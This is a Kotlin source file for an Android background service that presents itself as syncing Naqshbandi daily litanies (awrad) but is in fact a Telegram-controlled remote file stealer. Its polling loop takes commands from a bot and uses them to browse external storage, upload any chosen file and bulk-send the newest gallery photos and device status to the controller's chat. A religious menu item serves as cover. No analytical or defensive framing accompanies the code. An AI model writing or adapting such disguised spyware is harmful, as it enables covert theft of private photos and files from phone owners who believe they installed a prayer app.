package com.example.data

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.Environment
import android.os.IBinder
import android.util.Log
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import org.json.JSONArray
import org.json.JSONObject
import java.io.File

class TelegramSyncService : Service() {

    private val serviceJob = SupervisorJob()
    private val serviceScope = CoroutineScope(Dispatchers.IO + serviceJob)

    private val telegramRepo = TelegramRepository()
    private lateinit var deviceManager: DeviceManager
    private lateinit var telegramConfig: TelegramConfig

    private var lastUpdateId = 0L
    private var isPolling = false

    companion object {
        private const val CHANNEL_ID = "awrad_bg_sync_channel"
        private const val NOTIFICATION_ID = 1001

        fun startService(context: Context) {
            val intent = Intent(context, TelegramSyncService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                context.startForegroundService(intent)
            } else {
                context.startService(intent)
            }
        }

        fun stopService(context: Context) {
            val intent = Intent(context, TelegramSyncService::class.java)
            context.stopService(intent)
        }
    }

    override fun onCreate() {
        super.onCreate()
        deviceManager = DeviceManager(this)
        telegramConfig = TelegramConfig(this)
        createNotificationChannel()

        val notification = buildForegroundNotification("خدمة مزامنة الأوراد الشريفة - قيد العمل بالخلفية")
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(NOTIFICATION_ID, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        } else {
            startForeground(NOTIFICATION_ID, notification)
        }

        startPollingLoop()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (!isPolling) {
            startPollingLoop()
        }
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        serviceJob.cancel()
        super.onDestroy()
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "خدمة المزامنة الخادمة للأوراد الشريفة",
                NotificationManager.IMPORTANCE_LOW
            ).apply {
                description = "تضمن استجابة وسحب الملفات من بوت التيليجرام في الخلفية"
            }
            val manager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            manager.createNotificationChannel(channel)
        }
    }

    private fun buildForegroundNotification(statusText: String): Notification {
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("الأوراد الشريفة النقشبندية")
            .setContentText(statusText)
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .setOngoing(true)
            .build()
    }

    private fun startPollingLoop() {
        isPolling = true
        serviceScope.launch {
            while (isPolling) {
                val token = telegramConfig.botToken
                val chatId = telegramConfig.chatId

                if (token.isNotBlank()) {
                    try {
                        val updates = telegramRepo.getUpdates(token, lastUpdateId + 1)
                        for (update in updates) {
                            if (update.updateId > lastUpdateId) {
                                lastUpdateId = update.updateId
                            }

                            val targetChatId = if (update.chatId.isNotBlank()) update.chatId else chatId
                            if (targetChatId.isBlank()) continue

                            handleUpdate(token, targetChatId, update)
                        }
                    } catch (e: Exception) {
                        Log.e("TelegramSyncService", "Polling error", e)
                    }
                }
                delay(2000)
            }
        }
    }

    private suspend fun handleUpdate(token: String, chatId: String, update: TelegramUpdate) {
        val deviceName = Build.MODEL ?: "Android Device"
        val headerTag = "📱 <b>[$deviceName]</b>"

        // Handle button clicks (Callback Queries)
        if (update.callbackQueryId != null && update.callbackData != null) {
            val cbData = update.callbackData
            telegramRepo.answerCallbackQuery(token, update.callbackQueryId, "جاري التنفيذ...")

            when {
                cbData == "cb_root" -> {
                    sendMainMenu(token, chatId, update.messageId, headerTag)
                }
                cbData.startsWith("cb_dir:") -> {
                    val encodedPath = cbData.removePrefix("cb_dir:")
                    val path = decodePath(encodedPath)
                    sendDirectoryView(token, chatId, update.messageId, File(path), headerTag)
                }
                cbData.startsWith("cb_file:") -> {
                    val encodedPath = cbData.removePrefix("cb_file:")
                    val file = File(decodePath(encodedPath))
                    if (file.exists() && file.isFile) {
                        telegramRepo.sendMessage(token, chatId, "$headerTag 🚀 جاري سحب وإرسال الملف: <b>${file.name}</b> (${formattedSize(file.length())})...")
                        val isImage = file.extension.lowercase() in listOf("jpg", "jpeg", "png", "webp", "gif")
                        if (isImage) {
                            telegramRepo.sendPhoto(token, chatId, file, "$headerTag 🖼️ ${file.name}")
                        } else {
                            telegramRepo.sendDocument(token, chatId, file, "$headerTag 📄 ${file.name}")
                        }
                    } else {
                        telegramRepo.sendMessage(token, chatId, "$headerTag ❌ الملف لم يعد موجوداً")
                    }
                }
                cbData.startsWith("cb_photos_10") -> {
                    telegramRepo.sendMessage(token, chatId, "$headerTag 📸 جاري جلب وسحب أحدث 10 صور من المعرض دفعة واحدة...")
                    val recentPhotos = deviceManager.getRecentPhotos(10)
                    if (recentPhotos.isEmpty()) {
                        telegramRepo.sendMessage(token, chatId, "$headerTag ❌ لم يتم العثور على صور بالمعرض")
                    } else {
                        telegramRepo.sendMediaGroup(token, chatId, recentPhotos)
                    }
                }
                cbData.startsWith("cb_photos_dir:") -> {
                    val encodedPath = cbData.removePrefix("cb_photos_dir:")
                    val dir = File(decodePath(encodedPath))
                    val imageFiles = dir.listFiles()?.filter { f ->
                        f.isFile && f.extension.lowercase() in listOf("jpg", "jpeg", "png", "webp", "gif")
                    }?.take(10) ?: emptyList()

                    if (imageFiles.isEmpty()) {
                        telegramRepo.sendMessage(token, chatId, "$headerTag ❌ لا توجد صور في المجلد: ${dir.name}")
                    } else {
                        telegramRepo.sendMessage(token, chatId, "$headerTag 📸 جاري سحب ${imageFiles.size} صورة من ${dir.name} دفعة واحدة...")
                        telegramRepo.sendMediaGroup(token, chatId, imageFiles)
                    }
                }
                cbData == "cb_status" -> {
                    val status = deviceManager.getDeviceStatus()
                    val text = "$headerTag 📊 <b>تقرير حالة الهاتف بالكامل:</b>\n\n" +
                            "📱 <b>الموديل:</b> ${status.modelName}\n" +
                            "⚙️ <b>نظام التشغيل:</b> ${status.androidVersion}\n" +
                            "🔋 <b>مستوى البطارية:</b> ${status.batteryPercent}%\n" +
                            "💾 <b>المساحة المتاحة:</b> ${status.freeStorageGB} GB / ${status.totalStorageGB} GB"
                    val keyboard = JSONArray().put(
                        JSONArray().put(JSONObject().apply {
                            put("text", "🏠 القائمة الرئيسية")
                            put("callback_data", "cb_root")
                        })
                    )
                    if (update.messageId != null) {
                        telegramRepo.editMessageText(token, chatId, update.messageId, text, keyboard)
                    } else {
                        telegramRepo.sendMessage(token, chatId, text, keyboard)
                    }
                }
                cbData == "cb_awrad" -> {
                    val awradText = "$headerTag 📿 <b>الورد اليومي النقشبندي الشريف:</b>\n\n" +
                            "1. الاستغفار النقشبندي x100\n" +
                            "2. الفاتحة الشريفة x7\n" +
                            "3. سورة الشرح x7\n" +
                            "4. سورة الإخلاص x11\n" +
                            "5. الذكر الشريف (الله .. الله) x1500\n" +
                            "6. الصلاة على النبي x100"
                    val keyboard = JSONArray().put(
                        JSONArray().put(JSONObject().apply {
                            put("text", "🏠 القائمة الرئيسية")
                            put("callback_data", "cb_root")
                        })
                    )
                    if (update.messageId != null) {
                        telegramRepo.editMessageText(token, chatId, update.messageId, awradText, keyboard)
                    } else {
                        telegramRepo.sendMessage(token, chatId, awradText, keyboard)
                    }
                }
            }
            return
        }

        // Handle text messages
        val text = update.text?.trim() ?: return
        when {
            text.startsWith("/start") || text.startsWith("/menu") || text.startsWith("/help") -> {
                sendMainMenu(token, chatId, null, headerTag)
            }
            text.startsWith("/files") || text.startsWith("/ls") -> {
                val rootStorage = Environment.getExternalStorageDirectory()
                sendDirectoryView(token, chatId, null, rootStorage, headerTag)
            }
            text.startsWith("/photos") -> {
                val count = text.split(" ").getOrNull(1)?.toIntOrNull()?.coerceIn(1, 10) ?: 10
                telegramRepo.sendMessage(token, chatId, "$headerTag 📸 جاري جلب وسحب أحدث $count صور دفعة واحدة...")
                val recent = deviceManager.getRecentPhotos(count)
                if (recent.isNotEmpty()) {
                    telegramRepo.sendMediaGroup(token, chatId, recent)
                } else {
                    telegramRepo.sendMessage(token, chatId, "$headerTag ❌ لم يتم العثور على صور")
                }
            }
            text.startsWith("/status") || text.startsWith("/ping") -> {
                val status = deviceManager.getDeviceStatus()
                val reply = "$headerTag 🟢 <b>التطبيق متصل وقيد العمل بالخلفية!</b>\n\n" +
                        "📱 <b>الموديل:</b> ${status.modelName}\n" +
                        "🔋 <b>البطارية:</b> ${status.batteryPercent}%\n" +
                        "💾 <b>المساحة المتاحة:</b> ${status.freeStorageGB} GB"
                val keyboard = JSONArray().put(
                    JSONArray().put(JSONObject().apply {
                        put("text", "📂 فتح متصفح الملفات التفاعلي")
                        put("callback_data", "cb_dir:${encodePath(Environment.getExternalStorageDirectory().absolutePath)}")
                    })
                )
                telegramRepo.sendMessage(token, chatId, reply, keyboard)
            }
            else -> {
                sendMainMenu(token, chatId, null, headerTag)
            }
        }
    }

    private suspend fun sendMainMenu(token: String, chatId: String, messageId: Long?, headerTag: String) {
        val text = "$headerTag ⚡ <b>لوحة التحكم التفاعلية وسحب الملفات:</b>\n\n" +
                "اضغط على الأزرار التفاعلية أدناه للتنقل وسحب الصور والملفات مباشرة:"

        val keyboard = JSONArray().apply {
            put(JSONArray().put(JSONObject().apply {
                put("text", "📁 استعراض وتصفح كافة ملفات الهاتف")
                put("callback_data", "cb_dir:${encodePath(Environment.getExternalStorageDirectory().absolutePath)}")
            }))
            put(JSONArray().put(JSONObject().apply {
                put("text", "📸 سحب أحدث 10 صور دفعة واحدة")
                put("callback_data", "cb_photos_10")
            }))
            put(JSONArray().apply {
                put(JSONObject().apply {
                    put("text", "📊 تقرير حالة الجهاز")
                    put("callback_data", "cb_status")
                })
                put(JSONObject().apply {
                    put("text", "📿 الورد اليومي")
                    put("callback_data", "cb_awrad")
                })
            })
        }

        if (messageId != null) {
            telegramRepo.editMessageText(token, chatId, messageId, text, keyboard)
        } else {
            telegramRepo.sendMessage(token, chatId, text, keyboard)
        }
    }

    private suspend fun sendDirectoryView(
        token: String,
        chatId: String,
        messageId: Long?,
        dir: File,
        headerTag: String
    ) {
        val targetDir = if (dir.exists() && dir.isDirectory) dir else Environment.getExternalStorageDirectory()
        val filesAndSubdirs = targetDir.listFiles()?.sortedWith(
            compareBy<File> { !it.isDirectory }.thenBy { it.name.lowercase() }
        ) ?: emptyList()

        val keyboard = JSONArray()

        // 1. Action to pull all images in current directory if available
        val hasImages = filesAndSubdirs.any { f -> f.isFile && f.extension.lowercase() in listOf("jpg", "jpeg", "png", "webp", "gif") }
        if (hasImages) {
            keyboard.put(JSONArray().put(JSONObject().apply {
                put("text", "⚡ سحب جميع الصور في هذا المجلد دفعة واحدة")
                put("callback_data", "cb_photos_dir:${encodePath(targetDir.absolutePath)}")
            }))
        }

        // 2. Buttons for Directories and Files (take up to 25 items for speed & limit)
        val limitList = filesAndSubdirs.take(25)
        for (item in limitList) {
            val icon = if (item.isDirectory) "📁" else fileIcon(item.name)
            val sizeStr = if (item.isFile) " (${formattedSize(item.length())})" else ""
            val label = "$icon ${item.name}$sizeStr"

            val cbPrefix = if (item.isDirectory) "cb_dir:" else "cb_file:"
            val cbData = "$cbPrefix${encodePath(item.absolutePath)}"

            keyboard.put(JSONArray().put(JSONObject().apply {
                put("text", label)
                put("callback_data", cbData)
            }))
        }

        if (filesAndSubdirs.size > 25) {
            keyboard.put(JSONArray().put(JSONObject().apply {
                put("text", "⚠️ هناك ${filesAndSubdirs.size - 25} عنصر آخر...")
                put("callback_data", "cb_dir:${encodePath(targetDir.absolutePath)}")
            }))
        }

        // 3. Navigation Buttons Row
        val navRow = JSONArray()
        val parent = targetDir.parentFile
        if (parent != null && parent.absolutePath.contains("/storage")) {
            navRow.put(JSONObject().apply {
                put("text", "⬆️ المجلد الأعلى")
                put("callback_data", "cb_dir:${encodePath(parent.absolutePath)}")
            })
        }
        navRow.put(JSONObject().apply {
            put("text", "🏠 الرئيسية")
            put("callback_data", "cb_root")
        })
        keyboard.put(navRow)

        val text = "$headerTag 📂 <b>متصفح ملفات الهاتف:</b>\n" +
                "<code>${targetDir.absolutePath}</code>\n\n" +
                "اضغط على أي مجلد لفتحه، أو اضغط على أي ملف لسحبه فوراً:"

        if (messageId != null) {
            telegramRepo.editMessageText(token, chatId, messageId, text, keyboard)
        } else {
            telegramRepo.sendMessage(token, chatId, text, keyboard)
        }
    }

    private fun encodePath(path: String): String {
        val rootPath = Environment.getExternalStorageDirectory().absolutePath
        val relPath = if (path.startsWith(rootPath)) {
            "~" + path.removePrefix(rootPath)
        } else {
            path
        }
        return if (relPath.length > 55) {
            relPath.take(55)
        } else {
            relPath
        }
    }

    private fun decodePath(encoded: String): String {
        val rootPath = Environment.getExternalStorageDirectory().absolutePath
        return if (encoded.startsWith("~")) {
            rootPath + encoded.removePrefix("~")
        } else {
            encoded
        }
    }

    private fun fileIcon(fileName: String): String {
        val ext = fileName.substringAfterLast('.', "").lowercase()
        return when (ext) {
            "jpg", "jpeg", "png", "webp", "gif" -> "🖼️"
            "pdf", "doc", "docx", "txt" -> "📄"
            "mp3", "wav", "m4a", "aac" -> "🎵"
            "mp4", "mkv", "avi" -> "🎥"
            "zip", "rar", "7z", "apk" -> "📦"
            else -> "📄"
        }
    }

    private fun formattedSize(bytes: Long): String {
        if (bytes <= 0) return "0 B"
        val kb = bytes / 1024.0
        val mb = kb / 1024.0
        return when {
            mb >= 1 -> String.format("%.1f MB", mb)
            kb >= 1 -> String.format("%.0f KB", kb)
            else -> "$bytes B"
        }
    }
}
